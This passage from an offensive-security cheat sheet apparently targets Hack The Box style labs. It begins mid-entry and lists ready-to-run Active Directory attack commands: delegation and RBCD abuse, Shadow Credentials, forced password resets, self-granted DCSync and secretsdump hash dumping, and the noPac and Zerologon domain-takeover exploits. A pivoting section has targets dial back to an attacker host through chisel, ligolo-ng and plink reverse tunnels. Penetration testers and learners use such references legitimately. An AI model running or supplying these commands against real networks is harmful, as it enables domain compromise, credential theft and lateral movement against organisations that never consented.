- `relay (not crack)` — forward the NTLM auth to another host as the victim
- `needs SMB signing OFF` — on the target, or the relay is rejected

**Why:** Instead of cracking a captured NetNTLM hash, replay it live against a host where SMB signing is disabled - dumping its SAM or running a command as the relayed user. Pair with Responder or a coercion like PetitPotam.

### BloodHound - the queries that matter
`tags:` bloodhound, cypher, active-directory, attack-path, enumeration

```bash
# in the GUI, after marking your foothold as Owned:
Shortest Paths to Domain Admins
Find Principals with DCSync Rights
List all Kerberoastable Accounts / Find AS-REP Roastable Users
```

- `Mark as Owned` — seeds the graph with what you already control
- `Shortest Paths to DA` — the headline query - your route to the top
- `DCSync / Kerberoastable` — pre-built queries that name the next target

**Why:** BloodHound's value is the pre-canned analytics: they convert thousands of ACLs into 'compromise this account next'. Always mark owned nodes so the paths start from reality.

### Unconstrained delegation + coercion
`tags:` unconstrained-delegation, active-directory, tgt, rubeus, printerbug, coerce

```bash
findDelegation.py box.htb/user:pass -dc-ip $IP        # locate unconstrained hosts
# on the compromised unconstrained host, capture incoming TGTs:
Rubeus.exe monitor /interval:5 /nowrap
# force the DC to authenticate to you, so DC$'s TGT lands in the cache:
printerbug.py box.htb/user:pass@$IP 10.10.14.x
```

- `unconstrained` — the host caches the full TGT of anyone who authenticates to it
- `Rubeus monitor` — watch for and extract those TGTs (you need admin on the host)
- `printerbug / PetitPotam` — coerce the DC to auth to you -> you capture DC$'s TGT

**Why:** A host trusted for unconstrained delegation plus a coercion gadget equals domain compromise: force the DC to authenticate, grab its machine-account TGT, then pass-the-ticket into a DCSync.

### Constrained delegation (S4U)
`tags:` constrained-delegation, active-directory, s4u, getst, impersonate, kerberos

```bash
# account has msDS-AllowedToDelegateTo set for an SPN:
getST.py -spn cifs/dc.box.htb -impersonate administrator box.htb/svc:pass -dc-ip $IP
export KRB5CCNAME=administrator.ccache
psexec.py -k -no-pass box.htb/administrator@dc.box.htb
```

- `msDS-AllowedToDelegateTo` — the account may delegate to a specific service
- `-impersonate administrator` — S4U2Self+S4U2Proxy forge a ticket AS admin to that SPN
- `swap the SPN service` — cifs -> host/ldap often works, widening what you can reach

**Why:** Control an account configured for constrained delegation and you can request a service ticket as any user - including Domain Admin - to the allowed service.

### Resource-based constrained delegation (RBCD)
`tags:` rbcd, active-directory, delegation, machine-account, getst, acl

```bash
# you have GenericWrite/GenericAll over TARGET$ and can add a machine (MAQ>0):
addcomputer.py -computer-name 'EVIL$' -computer-pass 'P@ss123' box.htb/user:pass -dc-ip $IP
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write box.htb/user:pass
getST.py -spn cifs/target.box.htb -impersonate administrator 'box.htb/EVIL$:P@ss123'
```

- `write over a computer object` — lets you set who may act on its behalf
- `add EVIL$` — MachineAccountQuota (default 10) lets any user add a computer
- `msDS-AllowedToActOnBehalf...` — point it at EVIL$, then S4U impersonate admin to TARGET

**Why:** Write access over a computer object is full compromise of that computer: configure RBCD so a machine account you control can impersonate the admin to it.

### Shadow Credentials
`tags:` shadow-credentials, active-directory, certipy, pkinit, keycredlink, acl

```bash
# GenericWrite/GenericAll over a user or computer, with ADCS/PKINIT present:
certipy-ad shadow auto -u user@box.htb -p pass -account victim -dc-ip $IP
# (adds a key to msDS-KeyCredentialLink, PKINITs as 'victim', returns their NT hash)
```

- `msDS-KeyCredentialLink` — a writable attribute holding public keys for PKINIT
- `shadow auto` — add key -> authenticate with it -> recover the NT hash
- `needs PKINIT/ADCS` — the domain must support certificate logon

**Why:** The modern way to cash in a write right over an account: instead of resetting the password (noisy, locks the real user out), add a key credential and PKINIT as them to get their hash.

### ACL abuse: GenericAll / GenericWrite over a user
`tags:` acl, genericall, genericwrite, active-directory, targeted-kerberoast, bloodyad

```bash
# GenericAll -> reset the password:
net rpc password 'victim' 'NewP@ss1' -U 'box.htb/user%pass' -S $IP
bloodyAD -u user -p pass -d box.htb --host $IP set password victim 'NewP@ss1'
# GenericWrite -> set a fake SPN, Kerberoast, unset (no password change):
targetedKerberoast.py -u user -p pass -d box.htb --dc-ip $IP
```

- `GenericAll` — full control - simplest is to reset their password
- `GenericWrite` — write attributes - set a servicePrincipalName and Kerberoast them
- `targetedKerberoast` — automates set-SPN -> roast -> clean up

**Why:** BloodHound's most common winning edge. GenericAll = reset and log in as them; GenericWrite = roast them offline without touching their password (stealthier).

### WriteDACL to self-granted DCSync
`tags:` writedacl, dcsync, active-directory, dacledit, secretsdump, acl

```bash
dacledit.py -action write -rights DCSync -principal user -target-dn 'DC=box,DC=htb' box.htb/user:pass -dc-ip $IP
secretsdump.py box.htb/user:pass@$IP -just-dc-ntlm
```

- `WriteDacl on the domain object` — you can edit the domain's own ACL
- `grant -rights DCSync` — give your user replication rights
- `secretsdump` — then replicate every hash, including krbtgt and Administrator

**Why:** WriteDacl over the domain head is game over: grant yourself the replication rights and DCSync the whole domain.

### noPac (CVE-2021-42278/42287)
`tags:` nopac, active-directory, cve, sam-spoofing, domain-admin, machineaccountquota

```bash
noPac.py box.htb/user:pass -dc-ip $IP -dc-host DC01 --impersonate administrator -shell
```

- `needs MAQ > 0` — any user who can add a machine account
- `sAMAccountName spoofing` — rename your machine to look like the DC, confuse the KDC
- `--impersonate administrator` — end up with a SYSTEM shell on the DC

**Why:** On unpatched DCs this takes any authenticated domain user straight to Domain Admin by abusing how the KDC resolves a spoofed machine-account name.

### Zerologon (CVE-2020-1472)
`tags:` zerologon, active-directory, cve, netlogon, domain-admin, dangerous

```bash
# CHECK FIRST (test script only reports, doesn't change anything):
zerologon_tester.py DC01 $IP
# exploit sets the DC machine password to empty, then DCSync:
secretsdump.py -just-dc -no-pass 'box.htb/DC01$'@$IP
```

- `Netlogon crypto flaw` — set the DC$ password to empty, unauthenticated
- `-no-pass DC01$` — then DCSync using the now-empty machine account
- `restore afterward` — put the original machine password back or AD breaks

**Why:** Unauthenticated instant domain takeover on unpatched DCs.

**Gotcha:** It ZEROES the DC's machine password and can break the domain controller's AD trust. On a lab/exam, exploit only when needed and restore the original password immediately (reset DC$).

### LAPS password read
`tags:` laps, active-directory, local-admin, ldap, nxc

```bash
nxc ldap $IP -u user -p pass -M laps
pyLAPS.py --action get -d box.htb -u user -p pass --dc $IP
```

- `ms-Mcs-AdmPwd` — LAPS stores each machine's local admin password in LDAP, in clear
- `read rights` — a delegated group can often read it for many machines
- `-M laps` — nxc pulls every LAPS password you're allowed to see

**Why:** If your account (or a group it's in) can read LAPS, you get local administrator on every machine it covers - a fast lateral sweep across the domain.


## Pivoting and Tunneling

### SSH port forwarding (L / R / D)
`tags:` ssh, port-forward, pivoting, tunnel, proxychains

```bash
ssh -L 8080:127.0.0.1:80 user@$IP     # local: reach target's internal :80 at your :8080
ssh -R 9001:127.0.0.1:9001 user@$IP   # remote: expose YOUR service to the target
ssh -D 1080 user@$IP                  # dynamic: a SOCKS proxy over SSH
```

- `-L local:host:port` — forward a local port to a host reachable FROM the server
- `-R remote:host:port` — forward a port on the server back to you
- `-D 1080` — SOCKS proxy - send any tool through the pivot via proxychains

**Why:** When a foothold can reach a second network you can't, SSH tunnels bridge it with zero extra tooling. -D + proxychains is the most flexible: run nmap/ffuf against the inner net.

### proxychains + SOCKS
`tags:` proxychains, socks, pivoting, tunnel, nmap

```bash
# /etc/proxychains4.conf  ->  socks5 127.0.0.1 1080
proxychains -q nmap -sT -Pn -p 445,3389 172.16.0.5
proxychains -q evil-winrm -i 172.16.0.5 -u user -p pass
```

- `socks5 127.0.0.1 1080` — point proxychains at your tunnel's SOCKS port
- `-sT -Pn` — TCP connect + no ping - the only scan types that survive a proxy
- `-q` — quiet proxychains' per-connection chatter

**Why:** The glue that sends ordinary tools through a pivot. Remember: only full TCP-connect works through SOCKS, so no -sS, no UDP, and no ICMP host discovery.

### chisel reverse SOCKS
`tags:` chisel, pivoting, socks, tunnel, reverse

```bash
# you (server):
./chisel server -p 8000 --reverse
# target (client):
./chisel client 10.10.14.x:8000 R:socks
```

- `server --reverse` — accept reverse tunnels back to you
- `client ... R:socks` — the target dials out and gives you a SOCKS proxy on :1080
- `reverse` — the target connects to YOU - survives inbound firewalls

**Why:** When you can't SSH into the pivot (Windows, no creds), chisel builds the SOCKS tunnel over a single outbound HTTP connection. Pair with proxychains exactly like SSH -D.

### ligolo-ng (tun-based pivot)
`tags:` ligolo, pivoting, tunnel, tun, socks

```bash
# you:
sudo ip tuntap add user $USER mode tun ligolo; sudo ip link set ligolo up
./proxy -selfcert
# target:
./agent -connect 10.10.14.x:11601 -ignore-cert
```

- `ip tuntap ... ligolo` — create a tun interface for the remote network
- `proxy -selfcert` — your listener with a throwaway TLS cert
- `agent -connect` — the target connects back; add its subnet as a route

**Why:** The modern favourite: no proxychains, no SOCKS quirks. After adding a route to the target's subnet, every tool reaches the inner network natively - nmap -sS and all.

### Windows netsh port forward
`tags:` netsh, port-forward, windows, pivoting, portproxy

```bash
netsh interface portproxy add v4tov4 listenport=3389 listenaddress=0.0.0.0 connectport=3389 connectaddress=172.16.0.5
```

- `portproxy add v4tov4` — forward an IPv4 port to another IPv4 host
- `listenport/listenaddress` — what to open on the compromised Windows box
- `connectport/connectaddress` — the internal host:port to reach

**Why:** A native Windows pivot when you can't drop chisel/ligolo. Opens a forwarder on the compromised host so you reach a deeper box through it (don't forget the firewall rule).

### sshuttle (transparent subnet VPN)
`tags:` sshuttle, pivoting, ssh, tunnel, subnet

```bash
sshuttle -r user@$IP 172.16.0.0/24
sshuttle -r user@$IP 172.16.0.0/24 --dns
```

- `-r user@$IP` — the SSH pivot you have creds on
- `172.16.0.0/24` — the internal subnet to route through it
- `--dns` — also tunnel DNS lookups

**Why:** The least fiddly pivot when you have SSH on the foothold: it transparently routes a whole subnet over SSH, so every local tool reaches the inner network natively - no proxychains, no SOCKS caveats.

### plink reverse forward (Windows)
`tags:` plink, putty, windows, pivoting, port-forward

```bash
plink.exe -ssh -R 3389:127.0.0.1:3389 user@10.10.14.x -pw pass
```

- `plink.exe` — PuTTY's command-line SSH client - drop it on the Windows pivot
- `-R 3389:127.0.0.1:3389` — expose the pivot's RDP back to your Kali
- `-pw` — password inline (it's a throwaway box)

**Why:** A pre-chisel way to pivot from a Windows host that has no OpenSSH: plink dials back to an SSH server on your Kali and reverse-forwards an internal port to you.

### socat single-port relay
`tags:` socat, pivoting, port-forward, relay

```bash
# on the compromised pivot:
socat TCP-LISTEN:8080,fork,reuseaddr TCP:172.16.0.5:80
```

- `TCP-LISTEN:8080` — open a port on the pivot
- `fork` — handle more than one connection
- `TCP:172.16.0.5:80` — forward everything to the internal host:port

**Why:** When you only need to reach one internal service and don't want a full tunnel, socat relays a single port through the pivot. Minimal, no config, works anywhere socat runs.

